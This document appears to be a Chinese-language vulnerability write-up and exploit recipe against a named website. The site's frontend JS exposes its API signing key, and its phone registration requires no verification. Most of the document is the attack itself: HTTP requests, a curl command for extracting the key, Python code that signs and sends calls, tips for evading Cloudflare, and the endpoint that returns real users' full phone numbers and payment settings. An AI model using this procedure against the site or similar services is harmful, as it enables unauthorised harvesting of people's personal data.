# zzpknavi.com：开放手机号注册（零短信/零图形验证）+ 前端硬编码签名密钥 → 任意人自注册即读真实用户完整手机号

## 原理
目标为自研 SPA + /api 网关（Cloudflare 前置）。全部接口要求参数内 MD5 sign，签名的 key 明文内嵌在公开前端 JS 里 → 任何人可离线构造合法请求；而注册开关全开且不校验短信/图形验证码/邀请码 → 无需任何既有凭据即可取得服务端认可的真实会话（Access-Token）。会话门槛形同虚设后，业务只做“有无 token”校验的接口即可被批量拉取。

## 第 0 步 确认注册链路无验证

    POST /api/user/getRegisterSetting HTTP/1.1
    Host: zzpknavi.com
    Content-Type: application/json
    Front-Host: zzpknavi.com

    {}

期望（四项同时满足）：

    {"code":1,"data":{"switch_phone_register":1,
                      "switch_phone_register_sms_verify":0,
                      "switch_register_image_verify_code":0,
                      "switch_invite_code":0, ...}}

## 第 1 步 从公开前端取签名 key

    curl -sk --noproxy '*' 'https://zzpknavi.com/' | grep -oE 'assets/[A-Za-z0-9_.-]+\.js' | sort -u

逐个 chunk 下载后 grep 形如 40 位字母数字的 key 赋值（本例位于 `assets/reward_bg_light.<hash>.js`，hash 随构建变化，不要硬编码文件名）。**key 原值已在入库时脱敏，使用时现场提取。**

## 第 2 步 计算 sign

规则：参与签名的参数按键名升序，拼成 `k=v` 并用 `&` 连接，末尾追加 `key=<KEY>`，对整串做 MD5（小写）。ts 为当前秒级时间戳，先定 ts 再算 sign；空值参数（`captcha_key=""`、`invite_code=""` 等）也要参与拼接；参数值按原样，不做 URL 编码。

```python
import hashlib, time, json, requests

BASE = "https://zzpknavi.com"
KEY  = "<从 assets/reward_bg_light.<hash>.js 现场提取的 key>"

def sign(params: dict) -> str:
    s = "&".join(f"{k}={params[k]}" for k in sorted(params))
    return hashlib.md5((s + "&key=" + KEY).encode()).hexdigest()

S = requests.Session()
S.trust_env = False          # 绕开本机 fake-IP / 全局代理时用；否则删掉
H = {"Content-Type": "application/json", "Front-Host": "zzpknavi.com"}

def call(path, body, token=None):
    body = dict(body); body["ts"] = int(time.time()); body["sign"] = sign(body)
    h = dict(H)
    if token: h["Access-Token"] = token
    r = S.post(BASE + path, headers=h, data=json.dumps(body), timeout=20, verify=False)
    print(path, r.status_code, r.text[:600])
    return r.json()
```

## 第 3 步 注册（无需短信/图形验证）

    POST /api/user/phoneRegister HTTP/1.1
    Host: zzpknavi.com
    Content-Type: application/json
    Front-Host: zzpknavi.com

    {"phone":"3001234567","phone_prefix":"92","password":"Test123456","password2":"Test123456",
     "captcha_key":"","invite_code":"","hadRegister":0,"ch":"","ad_click_id":"",
     "cf_turnstile_response":"","ali_captcha_verify_param":"","fingerprint":"f4130b5b...",
     "ts":<now>,"sign":"<md5>"}

成功返回：

    200 {"code":1,"data":{"accessToken":"<REDACTED>","refreshToken":"<REDACTED>"}}

`phone` 为去掉区号的本地号，`phone_prefix` 为国家码（本例 92）。captcha / turnstile / 邀请码全部留空即可。

## 第 4 步 验证 token 是真实会话

    POST /api/user/getUserInfo HTTP/1.1
    Host: zzpknavi.com
    Content-Type: application/json
    Access-Token: <accessToken>

    {"ts":<now>,"sign":"<md5>"}

返回：

    200 {"code":1,"data":{"user_id":10046,"username":"923001234567",
                          "phone":"923001234567","balance":0}}

注意认证头名是 `Access-Token`，不是 `Authorization`。

## 第 5 步 批量读取真实用户完整手机号

    POST /api/pddActivity/getSharePhoneNumberList HTTP/1.1
    Host: zzpknavi.com
    Content-Type: application/json
    Access-Token: <accessToken>

    {"ts":<now>,"sign":"<md5>"}

返回（示例手机号已打码）：

    200 {"code":1,"data":["9231****8177","9233****4556","9232****9639",
         "9231****2390","9232****1750", ... 共 15 个完整手机号],"msg":"success"}

同一 token 还可读取：

    /withdraw/getWithdrawConfig      -> 提现配置
    /withdraw/getWithdrawReceiveType -> 提现收款方式
    /payment/getPayMethodList        -> 支付方式（JazzCash / Easypaisa / QR）
    /payment/getRechargeConfig       -> 充值配置（min100 / max50000 / 日 30 次）

全部 200 code=1。

## 判据（缺一不可）
1. getRegisterSetting：`switch_phone_register=1` 且三项验证开关全 0；
2. phoneRegister：code=1 并下发 accessToken；
3. getUserInfo：用该 token 返回自身 user_id / phone；
4. getSharePhoneNumberList：code=1 且 data 为非空完整手机号数组。

## 常见失败原因
- **sign 不匹配**：参数集多/漏、未按 key 升序、空值参数被丢掉、ts 用了毫秒或已过期、key 取到了别的 chunk。
- **code!=1**：号码已注册（换号，或 hadRegister=1）、区号与号码形态不符、前端发版改了字段名。
- **403 / Cloudflare challenge**：出口 IP 被 CF 拦，换出口并带正常浏览器 UA。
- **401**：token 头名写错，必须叫 `Access-Token`。

## 影响面
未授权（但经自注册合法化）读取至少 15 个真实用户完整手机号，并暴露提现/支付/充值资金配置；配合该站其他接口可继续横向。根因是“公开前端密钥 + 开放注册”叠加，单修注册验证或单改密钥都不足以闭环。